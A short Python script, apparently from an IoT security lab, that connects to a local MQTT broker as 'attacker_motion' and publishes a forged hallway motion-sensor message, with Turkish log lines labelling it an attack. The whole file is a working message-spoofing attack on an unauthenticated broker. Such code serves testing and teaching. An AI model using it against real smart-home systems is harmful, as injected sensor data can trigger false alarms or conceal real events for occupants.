import time
import json
import paho.mqtt.client as mqtt

BROKER = "127.0.0.1"
PORT = 1883
TOPIC = "smart_home/hallway/motion"

def run_attack():
    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id="attacker_motion")
    client.connect(BROKER, PORT, 60)
    
    payload = {
        "device_id": "motion_sensor_hallway",
        "status": "motion_detected",
        "raw_message": "UNAUTHORIZED_MOTION_BREACH"
    }
    
    print(f"[SALDIRI] Hareket ihlali paketi gonderiliyor: {TOPIC}")
    client.publish(TOPIC, json.dumps(payload))
    time.sleep(1)
    client.disconnect()
    print("[SALDIRI] Paket gonderildi.")

if __name__ == "__main__":
    run_attack()